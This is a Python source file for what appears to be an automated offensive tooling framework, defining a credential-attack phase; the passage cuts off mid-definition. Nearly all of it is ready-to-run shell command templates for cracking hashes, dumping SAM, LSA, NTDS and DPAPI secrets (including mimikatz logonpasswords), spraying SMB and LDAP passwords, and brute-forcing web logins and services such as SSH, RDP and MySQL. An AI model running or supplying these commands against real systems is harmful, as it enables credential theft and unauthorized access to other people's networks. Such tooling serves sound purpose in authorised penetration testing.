#!/usr/bin/env python3
import hashlib
import json
import os
import re
import shutil
import socket
import subprocess
import sys
import time
import urllib.parse

VERSION = "2.0.0"
PHASE = {"id": "credentials", "name": "Credentials", "order": 7}
RUNNER = "script"
BINARY = "phases/credentials/credentials.py"

TIMEOUTS = {"short": 60, "normal": 900, "long": 3600, "crawl": 1800}

CAPS = []


def payload_dir():
    v = os.environ.get("E84N_PAYLOAD_DIR", "").strip()
    if v:
        return os.path.abspath(v)
    d = os.environ.get("E84N_DATA_DIR", "").strip() or "./data"
    return os.path.abspath(os.path.join(d, "payloads"))


def slug(s):
    s = re.sub(r"[^A-Za-z0-9._-]+", "_", str(s or "").strip())
    return s.strip("_") or "x"


def norm(s):
    return re.sub(r"[^a-z0-9]+", "", str(s).lower())


def sha256_file(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()


def tailscale_ip():
    exe = shutil.which("tailscale")
    if not exe:
        return ""
    for attempt in (0, 1):
        try:
            r = subprocess.run([exe, "ip", "-4"], capture_output=True, text=True, timeout=10)
            for line in (r.stdout or "").splitlines():
                ip = line.strip()
                if re.match(r"^\d+\.\d+\.\d+\.\d+$", ip):
                    return ip
        except Exception:
            pass
        if attempt == 0:
            try:
                subprocess.run([exe, "up", "--accept-routes", "--timeout", "30s"],
                               capture_output=True, text=True, timeout=45)
            except Exception:
                pass
    try:
        r = subprocess.run([exe, "status", "--json"], capture_output=True, text=True, timeout=10)
        data = json.loads(r.stdout or "{}")
        for ip in (data.get("Self") or {}).get("TailscaleIPs") or []:
            if re.match(r"^\d+\.\d+\.\d+\.\d+$", ip):
                return ip
    except Exception:
        pass
    return ""


def primary_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("1.1.1.1", 53))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def default_lhost():
    return tailscale_ip() or primary_ip()


def default_lport():
    for p in range(9201, 9240):
        s = socket.socket()
        try:
            s.bind(("0.0.0.0", p))
            s.close()
            return str(p)
        except OSError:
            s.close()
    return "9201"


def cl(pat):
    p = pat.replace("'", "")
    return ("clean", "grep -Ei '%s' {tmp} 2>/dev/null | sort -u > {out} || true" % p)


def cap(cid, label, summary, risk, noise, inputs, ops, mitre=None, provides=None, network=True, timeout=900):
    CAPS.append({
        "id": cid,
        "phase": "credentials",
        "label": " ".join(str(label).upper().split()),
        "summary": summary,
        "risk": risk,
        "noise": noise,
        "mitre": mitre or ["T1110", "T1003"],
        "platforms": ["linux", "windows", "macos", "android"],
        "privileges": ["none"],
        "network": network,
        "parser": "lines",
        "timeout": int(timeout),
        "opsec_safe": noise in ("silent", "low"),
        "schema": 3,
        "requires_artifacts": [],
        "provides": provides or ["credential:valid", "credential:hash"],
        "inputs": inputs,
        "operations": ops,
    })


def op(name, out, steps, inputs=None, hint="", timeout_class="normal",
       noise="medium", success="", network=True, artifact=None):
    name = " ".join(str(name).upper().split())
    return {
        "name": name,
        "label": name,
        "timeout": TIMEOUTS.get(timeout_class, 900),
        "parser": "lines",
        "out_file": out,
        "inputs": inputs,
        "runner": RUNNER,
        "binary": BINARY,
        "args": [],
        "output": "lines",
        "network": network,
        "post": [],
        "post_inputs": [],
        "success_regex": success,
        "failure_regex": "",
        "timeout_class": timeout_class,
        "noise": noise,
        "opsec_safe": noise in ("silent", "low"),
        "idempotent": True,
        "hint": hint,
        "artifact": artifact,
        "steps": steps,
    }


TARGET = [{"key": "target", "type": "target", "required": True}]
URL = [{"key": "url", "type": "url", "required": True}]
HASH = [{"key": "hash", "type": "text", "required": True}]
RHOST_CRED = [{"key": "rhost", "type": "target", "required": True},
              {"key": "username", "type": "username", "required": False, "default": "administrator"},
              {"key": "password", "type": "password", "required": False, "default": ""}]
URL_CRED = [{"key": "url", "type": "url", "required": True},
            {"key": "username", "type": "username", "required": False, "default": "admin"},
            {"key": "password", "type": "password", "required": False, "default": ""},
            {"key": "login_path", "type": "text", "required": False, "default": ""}]

F_VALID = "SUCCESS|valid|Pwn3d|password|found|OK|STATUS|Login|Welcome|200|302"
F_HASH = "NTLM|:\\$|\\$krb5|hash|\\$2[aby]\\$|\\$6\\$|\\$1\\$|\\$argon|\\$pbkdf2|aad3b"
F_SECRET = "AKIA|ghp_|sk_live|xox|AIza|PRIVATE KEY|password|secret|token|BEGIN"

USERS_WL = "/usr/share/seclists/Usernames/top-usernames-shortlist.txt"
PASS_WL = "/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-10000.txt"
ROCKYOU = "/usr/share/wordlists/rockyou.txt"
BEST64 = "/usr/share/hashcat/rules/best64.rule"


def wl(key):
    return "{wl:%s}" % key


def seed_t():
    return ("printf", "printf 'target=%s lhost=%s lport=%s\\n' '{target}' '{lhost}' '{lport}' > {tmp}")


def seed_u():
    return ("printf", "printf 'url=%s user=%s\\n' '{url}' '{username}' > {tmp}")


def seed_r():
    return ("printf", "printf 'rhost=%s user=%s\\n' '{rhost}' '{username}' > {tmp}")


cap("credentials.hash-identification", "HASH IDENTIFICATION",
    "Identify hash formats and map them to cracking modes",
    "R0", "silent", HASH, [
        op("Hash Identify", "credentials_hash_identification_identify.txt", [
            ("printf", "printf '%s\\n' '{hash}' > {tmp}"),
            ("hashid", "hashid '{hash}' >> {tmp} 2>&1"),
            ("hashid", "hashid -m '{hash}' >> {tmp} 2>&1"),
            cl("\\[\\+\\]|hashcat|MD5|SHA|NTLM|bcrypt|Mode"),
        ], success="hashcat", network=False),
        op("Hash Id Fallback", "credentials_hash_identification_fallback.txt", [
            ("printf", "printf '%s\\n' '{hash}' > {tmp}"),
            ("hash-identifier", "echo '{hash}' | hash-identifier >> {tmp} 2>&1"),
            cl("Possible|HASH:|Hash"),
        ], network=False),
        op("Hashcat Mode Suggest", "credentials_hash_identification_mode.txt", [
            ("printf", "printf 'hash=%s\\n' '{hash}' > {tmp}"),
            ("hashid", "hashid -m '{hash}' 2>/dev/null | grep -oE 'hashcat.*' >> {tmp}"),
            ("bash", "hashid -m '{hash}' 2>/dev/null | grep -oE '\\-m [0-9]+' | grep -oE '[0-9]+' | head -1 > {artifacts}/mode.txt"),
            ("cat", "cat {artifacts}/mode.txt >> {tmp} 2>/dev/null"),
            cl("^[0-9]+"),
        ], network=False),
        op("Pattern Triage", "credentials_hash_identification_pattern.txt", [
            ("printf", "printf '%s\\n' '{hash}' > {tmp}"),
            ("bash", "h='{hash}'; n=${#h}; echo \"len=$n\"; case $n in 32) echo md5-or-ntlm;; 40) echo sha1;; 56) echo sha224-or-ntlmv2;; 64) echo sha256;; 96) echo sha384;; 128) echo sha512;; *) echo unknown;; esac >> {tmp}"),
            ("bash", "echo '{hash}' | grep -qE '^\\$2[aby]\\$' && echo bcrypt >> {tmp}; echo '{hash}' | grep -qE '^\\$6\\$' && echo sha512crypt >> {tmp}; echo '{hash}' | grep -qE '^\\$1\\$' && echo md5crypt >> {tmp}; true"),
            cl("len=|md5|sha|bcrypt|unknown"),
        ], network=False),
        op("Ntlm Shape", "credentials_hash_identification_ntlm.txt", [
            ("printf", "printf '%s\\n' '{hash}' > {tmp}"),
            ("bash", "echo '{hash}' | grep -qiE '^[0-9a-f]{32}$' && echo 'ntlm candidate mode 1000' >> {tmp}"),
            ("bash", "echo '{hash}' | grep -qiE '^[0-9a-f]{32}:[0-9a-f]{32}$' && echo 'lm:ntlm pair mode 3000' >> {tmp}"),
            cl("ntlm|lm"),
        ], network=False),
        op("Krb Shape", "credentials_hash_identification_krb.txt", [
            ("printf", "printf '%s\\n' '{hash}' > {tmp}"),
            ("bash", "echo '{hash}' | grep -qE '^\\$krb5tgs\\$' && echo 'kerberoast mode 13100' >> {tmp}; echo '{hash}' | grep -qE '^\\$krb5asrep\\$' && echo 'asrep mode 18200' >> {tmp}; true"),
            cl("krb5|mode"),
        ], network=False),
        op("Mode List Grep", "credentials_hash_identification_modes.txt", [
            ("printf", "printf 'modes\\n' > {tmp}"),
            ("hashcat", "hashcat -h 2>/dev/null | grep -E '^\\s+(0|1000|1800|3200|13100|18200)\\s' >> {tmp}"),
            cl("^\\s+[0-9]+"),
        ], network=False),
        op("John Format List", "credentials_hash_identification_john.txt", [
            ("printf", "printf 'formats\\n' > {tmp}"),
            ("john", "john --list=formats 2>/dev/null | tr ',' '\\n' | grep -iE 'nt|sha|md5|krb' | head -30 >> {tmp}"),
            cl("^[a-z0-9-]+$"),
        ], network=False),
        op("Baseline Compute", "credentials_hash_identification_baseline.txt", [
            ("printf", "printf '%s\\n' '{hash}' > {artifacts}/hash.txt"),
            ("sha256sum", "printf '%s' '{hash}' | sha256sum >> {tmp}"),
            ("md5sum", "printf '%s' '{hash}' | md5sum >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], network=False),
        op("Crypt Cross Check", "credentials_hash_identification_crypt.txt", [
            ("printf", "printf 'crypt\\n' > {tmp}"),
            ("openssl", "openssl passwd -1 -salt 84n '84n' >> {tmp} 2>&1"),
            ("openssl", "openssl passwd -6 -salt 84n '84n' >> {tmp} 2>&1"),
            cl("^\\$1\\$|^\\$6\\$"),
        ], network=False),
        op("Record Hash", "credentials_hash_identification_record.txt", [
            ("printf", "printf '%s\\n' '{hash}' > {artifacts}/hash_record.txt"),
            ("hashid", "hashid '{hash}' >> {artifacts}/hash_record.txt 2>&1"),
            ("sha256sum", "sha256sum {artifacts}/hash_record.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/hash_record.txt", "txt"), network=False),
    ])

cap("credentials.hash-cracking", "HASH CRACKING",
    "Crack hashes with wordlists, rules and masks",
    "R2", "silent", [{"key": "hashes", "type": "file", "required": True},
                     {"key": "mode", "type": "text", "required": False, "default": ""}], [
        op("Auto Mode Crack", "credentials_hash_cracking_auto.txt", [
            ("printf", "printf 'hashes=%s\\n' '{hashes}' > {tmp}"),
            ("bash", "h=$(head -1 '{hashes}'); m=$(hashid -m \"$h\" 2>/dev/null | grep -oE '\\-m [0-9]+' | grep -oE '[0-9]+' | head -1); echo \"mode=${m:-0}\" >> {tmp}; echo \"${m:-0}\" > {artifacts}/automode.txt"),
            ("bash", "m=$(cat {artifacts}/automode.txt); hashcat -m \"$m\" -a 0 '{hashes}' {wl:rockyou} --quiet --potfile-path {artifacts}/pot 2>&1 | tail -5 >> {tmp}"),
            cl("Recovered|Status|Cracked|Exhausted"),
        ], timeout_class="long"),
        op("Dictionary Attack", "credentials_hash_cracking_dictionary.txt", [
            ("printf", "printf 'dict\\n' > {tmp}"),
            ("hashcat", "hashcat -m {mode} -a 0 '{hashes}' {wl:rockyou} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            ("hashcat", "hashcat -m {mode} '{hashes}' --show --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long"),
        op("Rule Attack", "credentials_hash_cracking_rules.txt", [
            ("printf", "printf 'rules\\n' > {tmp}"),
            ("hashcat", "hashcat -m {mode} -a 0 '{hashes}' {wl:rockyou} -r {wl:best64} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            ("hashcat", "hashcat -m {mode} '{hashes}' --show --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long"),
        op("Combination Attack", "credentials_hash_cracking_combination.txt", [
            ("printf", "printf 'combo\\n' > {tmp}"),
            ("hashcat", "hashcat -m {mode} -a 1 '{hashes}' {wl:rockyou} {wl:rockyou} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|Exhausted"),
        ], timeout_class="long"),
        op("Mask Brute", "credentials_hash_cracking_mask.txt", [
            ("printf", "printf 'mask\\n' > {tmp}"),
            ("hashcat", "hashcat -m {mode} -a 3 '{hashes}' '?u?l?l?l?l?d?d' --increment --increment-min 6 --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|Exhausted"),
        ], timeout_class="long"),
        op("John Wordlist", "credentials_hash_cracking_john.txt", [
            ("printf", "printf 'john\\n' > {tmp}"),
            ("john", "john --wordlist={wl:rockyou} --pot={artifacts}/john.pot '{hashes}' >> {tmp} 2>&1"),
            ("john", "john --show --pot={artifacts}/john.pot '{hashes}' >> {tmp} 2>&1"),
            cl(":"),
        ], timeout_class="long"),
        op("Show Cracked", "credentials_hash_cracking_show.txt", [
            ("printf", "printf 'show\\n' > {tmp}"),
            ("hashcat", "hashcat -m {mode} '{hashes}' --show --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl(":"),
        ]),
        op("Left Check", "credentials_hash_cracking_left.txt", [
            ("printf", "printf 'left\\n' > {tmp}"),
            ("hashcat", "hashcat -m {mode} '{hashes}' --left --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("[0-9a-f]{16,}"),
        ]),
        op("Benchmark", "credentials_hash_cracking_benchmark.txt", [
            ("printf", "printf 'bench\\n' > {tmp}"),
            ("hashcat", "hashcat -b -m {mode} 2>&1 | grep -iE 'speed|hash\\.' >> {tmp}"),
            cl("H/s|Speed"),
        ]),
        op("Plaintext Extract", "credentials_hash_cracking_plain.txt", [
            ("printf", "printf 'plain\\n' > {tmp}"),
            ("bash", "hashcat -m {mode} '{hashes}' --show --potfile-path {artifacts}/pot 2>/dev/null | awk -F: '{print $1\" \"$2}' > {artifacts}/cracked.txt"),
            ("bash", "cat {artifacts}/cracked.txt >> {tmp} 2>/dev/null"),
            ("bash", "wc -l {artifacts}/cracked.txt >> {tmp}"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/cracked.txt", "txt")),
        op("Crack Bundle", "credentials_hash_cracking_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "{ echo '# hashes'; cat '{hashes}'; echo '# cracked'; hashcat -m {mode} '{hashes}' --show --potfile-path {artifacts}/pot 2>/dev/null; } > {artifacts}/crack_bundle.txt"),
            ("sha256sum", "sha256sum {artifacts}/crack_bundle.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/crack_bundle.txt", "txt")),
    ], timeout=3600)

cap("credentials.ntlm-dump", "NTLM DUMP",
    "Dump SAM, LSA, DPAPI and NTDS material from domain hosts",
    "R3", "screaming", RHOST_CRED, [
        op("Sam Dump", "credentials_ntlm_dump_sam.txt", [
            seed_r(),
            ("secretsdump.py", "timeout 180 secretsdump.py '{username}:{password}@{rhost}' -just-dc-user Administrator >> {tmp} 2>&1"),
            cl(F_HASH),
        ], timeout_class="long"),
        op("Sam Local", "credentials_ntlm_dump_sam_local.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --sam >> {tmp} 2>&1"),
            cl(F_HASH),
        ]),
        op("Lsa Dump", "credentials_ntlm_dump_lsa.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --lsa >> {tmp} 2>&1"),
            cl(F_HASH),
        ]),
        op("Dpapi Dump", "credentials_ntlm_dump_dpapi.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --dpapi >> {tmp} 2>&1"),
            cl(F_HASH),
        ]),
        op("Ntds Dump", "credentials_ntlm_dump_ntds.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --ntds >> {tmp} 2>&1"),
            cl(F_HASH),
        ], timeout_class="long"),
        op("Mimikatz Logon", "credentials_ntlm_dump_mimikatz.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -M mimikatz -o COMMAND='sekurlsa::logonpasswords' >> {tmp} 2>&1"),
            cl(F_HASH),
        ], timeout_class="long"),
        op("Ntds File Parse", "credentials_ntlm_dump_ntdsfile.txt", [
            seed_r(),
            ("secretsdump.py", "timeout 240 secretsdump.py -sam SAM -system SYSTEM -ntds ntds.dit LOCAL >> {tmp} 2>&1"),
            cl(F_HASH),
        ], timeout_class="long"),
        op("Hash Column", "credentials_ntlm_dump_column.txt", [
            seed_r(),
            ("bash", "grep -hoE '[0-9a-f]{32}' {artifacts}/*.txt 2>/dev/null | sort -u > {artifacts}/ntlm_hashes.txt"),
            ("bash", "cat {artifacts}/ntlm_hashes.txt >> {tmp} 2>/dev/null"),
            ("bash", "wc -l {artifacts}/ntlm_hashes.txt >> {tmp}"),
            cl("[0-9a-f]{32}"),
        ], artifact=("{artifacts}/ntlm_hashes.txt", "txt")),
        op("Admin Filter", "credentials_ntlm_dump_admin.txt", [
            seed_r(),
            ("bash", "secretsdump.py '{username}:{password}@{rhost}' 2>/dev/null | grep -iE 'administrator|:500:' >> {tmp}"),
            cl("administrator|:500:"),
        ], timeout_class="long"),
        op("Kerberoast Crack", "credentials_ntlm_dump_kerb.txt", [
            seed_r(),
            ("hashcat", "hashcat -m 13100 -a 0 {artifacts}/kerberoast.txt {wl:rockyou} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long"),
        op("Asrep Crack", "credentials_ntlm_dump_asrep.txt", [
            seed_r(),
            ("hashcat", "hashcat -m 18200 -a 0 {artifacts}/asrep.txt {wl:rockyou} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long"),
        op("Dump Bundle", "credentials_ntlm_dump_bundle.txt", [
            seed_r(),
            ("bash", "grep -rhoE '^[A-Za-z0-9_.$-]+:[0-9]+:[0-9a-f]{32}:[0-9a-f]{32}:::' {artifacts}/*.txt 2>/dev/null | sort -u > {artifacts}/secrets.txt"),
            ("sha256sum", "sha256sum {artifacts}/secrets.txt >> {tmp}"),
            ("bash", "wc -l {artifacts}/secrets.txt >> {tmp}"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/secrets.txt", "txt")),
    ], timeout=3600)

cap("credentials.smb-auth-spray", "SMB AUTH SPRAY",
    "Test and spray SMB credentials with lockout awareness",
    "R2", "screaming", RHOST_CRED, [
        op("Single Cred", "credentials_smb_auth_spray_single.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl("SUCCESS|Pwn3d|STATUS"),
        ]),
        op("Password Policy", "credentials_smb_auth_spray_policy.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --pass-pol >> {tmp} 2>&1"),
            cl("Lockout|Threshold|Duration"),
        ]),
        op("User Enum", "credentials_smb_auth_spray_users.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --users >> {tmp} 2>&1"),
            ("bash", "grep -oE '\\\\[^\\\\]+\\\\[a-zA-Z0-9._-]+' {tmp} | sed 's/.*\\\\//' | sort -u > {artifacts}/users.txt 2>/dev/null"),
            ("bash", "wc -l {artifacts}/users.txt >> {tmp}"),
            cl("USERNAME|SUCCESS|^[0-9]"),
        ], artifact=("{artifacts}/users.txt", "txt")),
        op("Null Session", "credentials_smb_auth_spray_null.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '' -p '' >> {tmp} 2>&1"),
            cl("SUCCESS|STATUS"),
        ]),
        op("Spray Password", "credentials_smb_auth_spray_password.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u {wl:users} -p '{password}' --continue-on-success >> {tmp} 2>&1"),
            cl("\\[\\+\\]|SUCCESS"),
        ], success="SUCCESS", timeout_class="long"),
        op("Spray User", "credentials_smb_auth_spray_user.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p {wl:passwords} --continue-on-success >> {tmp} 2>&1"),
            cl("\\[\\+\\]|SUCCESS"),
        ], timeout_class="long"),
        op("User As Pass", "credentials_smb_auth_spray_useraspass.txt", [
            seed_r(),
            ("bash", "while read -r u; do out=$(nxc smb '{rhost}' -u \"$u\" -p \"$u\" 2>/dev/null); echo \"$out\" | grep -qi success && echo \"valid $u:$u\"; done < {wl:users} >> {tmp}"),
            cl("valid "),
        ], timeout_class="long"),
        op("Season Spray", "credentials_smb_auth_spray_season.txt", [
            seed_r(),
            ("bash", "y=$(date +%Y); for p in \"Summer${y}!\" \"Winter${y}!\" \"Autumn${y}!\" \"Spring${y}!\" \"Welcome1\" \"Password123!\"; do out=$(nxc smb '{rhost}' -u '{username}' -p \"$p\" 2>/dev/null); echo \"$out\" | grep -qi success && echo \"hit $p\"; done >> {tmp}"),
            cl("hit "),
        ], timeout_class="long"),
        op("Share Access", "credentials_smb_auth_spray_shares.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --shares >> {tmp} 2>&1"),
            cl("READ|WRITE"),
        ]),
        op("Signing Check", "credentials_smb_auth_spray_signing.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -M smbghost >> {tmp} 2>&1"),
            cl("signing|VULNERABLE|SUCCESS"),
        ]),
        op("Valid Bundle", "credentials_smb_auth_spray_bundle.txt", [
            seed_r(),
            ("bash", "cat {outdir}/credentials_smb_auth_spray_*.txt 2>/dev/null | grep -iE 'success|\\[\\+\\]|Pwn3d' | sort -u > {artifacts}/valid_smb.txt"),
            ("bash", "cat {artifacts}/valid_smb.txt >> {tmp} 2>/dev/null"),
            ("bash", "wc -l {artifacts}/valid_smb.txt >> {tmp}"),
            cl("^[0-9]|SUCCESS"),
        ], artifact=("{artifacts}/valid_smb.txt", "txt")),
        op("Ldap Spray", "credentials_smb_auth_spray_ldap.txt", [
            seed_r(),
            ("nxc", "nxc ldap '{rhost}' -u {wl:users} -p '{password}' --continue-on-success >> {tmp} 2>&1"),
            cl("SUCCESS"),
        ], timeout_class="long"),
    ], timeout=3600)

cap("credentials.http-auth-brute", "HTTP AUTH BRUTE",
    "Autonomous login form discovery, throttled cracking and session proof",
    "R2", "screaming", URL_CRED, [
        op("Login Discover", "credentials_http_auth_brute_discover.txt", [
            seed_u(),
            ("bash", "for p in /login /admin /signin /auth /user/login /wp-login.php /administrator /login.php /admin/login; do printf '%s ' \"$p\"; curl -sk -o /dev/null -w '%{http_code}\\n' --max-time 8 '{url}'$p; done >> {tmp}"),
            cl("^/[a-z0-9./_-]+ 200|^/[a-z0-9./_-]+ 401"),
        ]),
        op("Form Field Detect", "credentials_http_auth_brute_fields.txt", [
            seed_u(),
            ("bash", "curl -sk --max-time 15 '{url}{login_path}' > {artifacts}/login.html"),
            ("bash", "grep -oiE 'name=\"[^\"]+\"' {artifacts}/login.html | sed 's/name=//;s/\"//g' | sort -u > {artifacts}/fields.txt"),
            ("bash", "cat {artifacts}/fields.txt >> {tmp}"),
            cl("^[a-z_]+"),
        ], artifact=("{artifacts}/fields.txt", "txt")),
        op("Failure String", "credentials_http_auth_brute_failstr.txt", [
            seed_u(),
            ("bash", "curl -sk --max-time 15 -d 'username=84nnotreal&password=84nnotreal' '{url}{login_path}' > {artifacts}/fail.html"),
            ("bash", "grep -oiE 'invalid|incorrect|failed|wrong|denied|try again|not found' {artifacts}/fail.html | sort -u | head -5 > {artifacts}/failstr.txt"),
            ("bash", "cat {artifacts}/failstr.txt >> {tmp}"),
            cl("invalid|incorrect|failed|denied"),
        ], artifact=("{artifacts}/failstr.txt", "txt")),
        op("Throttled Form Brute", "credentials_http_auth_brute_throttled.txt", [
            seed_u(),
            ("hydra", "hydra -l '{username}' -P {wl:passwords} -t 4 -W 2 -f '{rhost}' http-post-form '{login_path}:username=^USER^&password=^PASS^:F=invalid' >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], success="password:", timeout_class="long"),
        op("Fast Form Brute", "credentials_http_auth_brute_fast.txt", [
            seed_u(),
            ("hydra", "hydra -l '{username}' -P {wl:passwords} -t 16 -f '{rhost}' http-post-form '{login_path}:username=^USER^&password=^PASS^:F=invalid' >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], timeout_class="long"),
        op("User Enum Brute", "credentials_http_auth_brute_userenum.txt", [
            seed_u(),
            ("hydra", "hydra -L {wl:users} -p '{password}' -t 8 -f '{rhost}' http-post-form '{login_path}:username=^USER^&password=^PASS^:F=invalid' >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], timeout_class="long"),
        op("Basic Auth Brute", "credentials_http_auth_brute_basic.txt", [
            seed_u(),
            ("hydra", "hydra -l '{username}' -P {wl:passwords} -t 8 -f '{rhost}' http-get '{login_path}' >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], timeout_class="long"),
        op("Digest Auth Brute", "credentials_http_auth_brute_digest.txt", [
            seed_u(),
            ("hydra", "hydra -l '{username}' -P {wl:passwords} -t 8 -f '{rhost}' http-get-form '{login_path}:username=^USER^&password=^PASS^:F=invalid' >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], timeout_class="long"),
        op("Ffuf Fallback", "credentials_http_auth_brute_ffuf.txt", [
            seed_u(),
            ("ffuf", "ffuf -u '{url}{login_path}' -X POST -d 'username={username}&password=FUZZ' -w {wl:passwords} -mc all -fc 200 -fs 0 -t 10 -p 0.1 -s >> {tmp} 2>&1"),
            cl("^[a-z0-9]"),
        ], timeout_class="long"),
        op("Session Proof", "credentials_http_auth_brute_proof.txt", [
            seed_u(),
            ("bash", "curl -sk -c {artifacts}/session.txt -o /dev/null -w '%{http_code}\\n' --max-time 15 -d 'username={username}&password={password}' '{url}{login_path}' >> {tmp}"),
            ("bash", "grep -cE 'session|token|auth' {artifacts}/session.txt 2>/dev/null >> {tmp}"),
            cl("^[0-9]{3}|[1-9]"),
        ], artifact=("{artifacts}/session.txt", "txt")),
        op("Lockout Probe", "credentials_http_auth_brute_lockout.txt", [
            seed_u(),
            ("bash", "for i in 1 2 3 4 5 6 7 8 9 10; do curl -sk -o /dev/null -w '%{http_code} %{time_total}\\n' --max-time 10 -d 'username=84nbad&password=bad' '{url}{login_path}'; done >> {tmp}"),
            cl("^[0-9]{3}"),
        ]),
        op("Default Creds", "credentials_http_auth_brute_defaults.txt", [
            seed_u(),
            ("bash", "for c in admin:admin admin:password admin:admin123 root:root administrator:password user:user; do u=${c%%:*}; p=${c##*:}; code=$(curl -sk -o /dev/null -w '%{http_code}' --max-time 10 -d \"username=$u&password=$p\" '{url}{login_path}'); echo \"$code $c\"; done >> {tmp}"),
            cl("^30[0-9] |^200 "),
        ]),
    ], timeout=3600)

cap("credentials.service-login-brute", "SERVICE LOGIN BRUTE",
    "Brute force network service authentication",
    "R2", "screaming", [{"key": "rhost", "type": "target", "required": True},
                        {"key": "username", "type": "username", "required": False, "default": "root"}], [
        op("Service Fingerprint", "credentials_service_login_brute_fingerprint.txt", [
            ("printf", "printf 'rhost=%s\\n' '{rhost}' > {tmp}"),
            ("nmap", "nmap -Pn -sV -p 21,22,23,445,1433,3306,3389,5432,5900 '{rhost}' >> {tmp} 2>&1"),
            cl("open|service"),
        ]),
        op("Ssh Brute", "credentials_service_login_brute_ssh.txt", [
            ("printf", "printf 'ssh %s\\n' '{rhost}' > {tmp}"),
            ("hydra", "hydra -l '{username}' -P {wl:passwords} -t 4 -f '{rhost}' ssh >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], success="password:", timeout_class="long"),
        op("Ftp Brute", "credentials_service_login_brute_ftp.txt", [
            ("printf", "printf 'ftp %s\\n' '{rhost}' > {tmp}"),
            ("hydra", "hydra -l '{username}' -P {wl:passwords} -t 4 -f '{rhost}' ftp >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], timeout_class="long"),
        op("Mysql Brute", "credentials_service_login_brute_mysql.txt", [
            ("printf", "printf 'mysql %s\\n' '{rhost}' > {tmp}"),
            ("hydra", "hydra -l root -P {wl:passwords} -t 4 -f '{rhost}' mysql >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], timeout_class="long"),
        op("Postgres Brute", "credentials_service_login_brute_postgres.txt", [
            ("printf", "printf 'pg %s\\n' '{rhost}' > {tmp}"),
            ("hydra", "hydra -l postgres -P {wl:passwords} -t 4 -f '{rhost}' postgres >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], timeout_class="long"),
        op("Rdp Brute", "credentials_service_login_brute_rdp.txt", [
            ("printf", "printf 'rdp %s\\n' '{rhost}' > {tmp}"),
            ("hydra", "hydra -l administrator -P {wl:passwords} -t 2 -f '{rhost}' rdp >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], timeout_class="long"),
        op("Smtp Brute", "credentials_service_login_brute_smtp.txt", [
            ("printf", "printf 'smtp %s\\n' '{rhost}' > {tmp}"),
            ("hydra", "hydra -l '{username}' -P {wl:passwords} -t 4 -f '{rhost}' smtp >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], timeout_class="long"),
        op("Ldap Brute", "credentials_service_login_brute_ldap.txt", [
            ("printf", "printf 'ldap %s\\n' '{rhost}' > {tmp}"),
            ("hydra", "hydra -l '{username}' -P {wl:passwords} -t 4 -f '{rhost}' ldap2 >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], timeout_class="long"),
        op("Vnc Brute", "credentials_service_login_brute_vnc.txt", [
            ("printf", "printf 'vnc %s\\n' '{rhost}' > {tmp}"),
            ("hydra", "hydra -P {wl:passwords} -t 2 -f '{rhost}' vnc >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], timeout_class="long"),
        op("Ftp Anonymous", "credentials_service_login_brute_anon.txt", [
            ("printf", "printf 'anon %s\\n' '{rhost}' > {tmp}"),
            ("nmap", "nmap -Pn -p 21 --script ftp-anon '{rhost}' >> {tmp} 2>&1"),
            cl("Anonymous|logged in"),
        ]),
        op("Ncrack Ssh", "credentials_service_login_brute_ncrack.txt", [
